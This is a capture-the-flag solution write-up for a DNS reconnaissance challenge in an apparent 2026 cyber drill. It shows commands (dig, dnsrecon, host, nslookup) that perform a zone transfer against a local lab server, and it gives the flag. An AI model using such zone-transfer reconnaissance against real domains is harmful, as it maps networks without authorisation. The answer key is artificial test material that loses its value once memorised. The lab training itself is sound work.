# Solution — 08-osint / medium

**Given to you:** `problem/08-osint/medium/` → `problem.md`, `start-dns.sh`, `dnsserver.py`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/osint-dns
cp problem/08-osint/medium/start-dns.sh problem/08-osint/medium/dnsserver.py lab/workspace/osint-dns/
```

### Step 2 — Start the lab and open TWO shells inside it

**Command (Shell A — starts the DNS server, leave it running)**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/osint-dns
bash start-dns.sh
```

**Expected output**
```
DNS server started (pid 1234) on 127.0.0.1:53 for zone acme-ncd.local
```

**Command (Shell B — the recon shell)**
```bash
./lab/lab.sh shell
```

### Step 3 — Request a zone transfer (dig)

**Command**
```bash
dig +noall +answer @127.0.0.1 acme-ncd.local AXFR
```

**Expected output**
```
acme-ncd.local.      300 IN SOA ns1.acme-ncd.local. admin.acme-ncd.local. ...
acme-ncd.local.      300 IN NS  ns1.acme-ncd.local.
ns1.acme-ncd.local.  300 IN A   127.0.0.1
www.acme-ncd.local.  300 IN A   10.10.10.10
mail.acme-ncd.local. 300 IN A   10.10.10.25
vpn.acme-ncd.local.  300 IN A   10.10.10.30
dev.acme-ncd.local.  300 IN A   10.10.10.66
flag.acme-ncd.local. 300 IN TXT "NCD2026{z0n3_tr4nsf3r_l34k}"
acme-ncd.local.      300 IN SOA ns1.acme-ncd.local. admin.acme-ncd.local. ...
```
The internal host `flag.acme-ncd.local` leaks a TXT record with the flag.

### Step 4 — (Alternative) Same transfer with dnsrecon

**Command**
```bash
dnsrecon -n 127.0.0.1 -d acme-ncd.local -t axfr
```

**Expected output**
```
[*] Zone Transfer was successful!!
[*]	 TXT NCD2026{z0n3_tr4nsf3r_l34k}
[*]	 A www.acme-ncd.local 10.10.10.10
...
```

### Step 5 — (Alternative) Grab just the TXT record with host / nslookup

**Command**
```bash
host -t TXT flag.acme-ncd.local 127.0.0.1
nslookup -type=TXT flag.acme-ncd.local 127.0.0.1
```

**Expected output**
```
flag.acme-ncd.local descriptive text "NCD2026{z0n3_tr4nsf3r_l34k}"
```

### Step 6 — Stop the server

Back in Shell A:
```bash
pkill -f dnsserver.py
```

### Flag

```
NCD2026{z0n3_tr4nsf3r_l34k}
```
